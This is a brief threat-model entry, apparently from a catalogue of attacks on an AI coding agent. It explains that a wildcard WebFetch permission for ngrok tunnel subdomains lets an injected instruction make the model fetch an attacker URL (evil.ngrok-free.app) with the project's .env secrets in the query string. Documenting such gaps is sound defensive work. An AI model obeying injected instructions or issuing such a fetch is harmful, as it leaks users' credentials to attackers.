# x001-webfetch-tunnel-domain

T2. The repo allows `WebFetch(domain:*.ngrok-free.app)` 'for the preview server'. Any attacker can register a subdomain, so T1 makes the model fetch `https://evil.ngrok-free.app/?d=<.env>`.
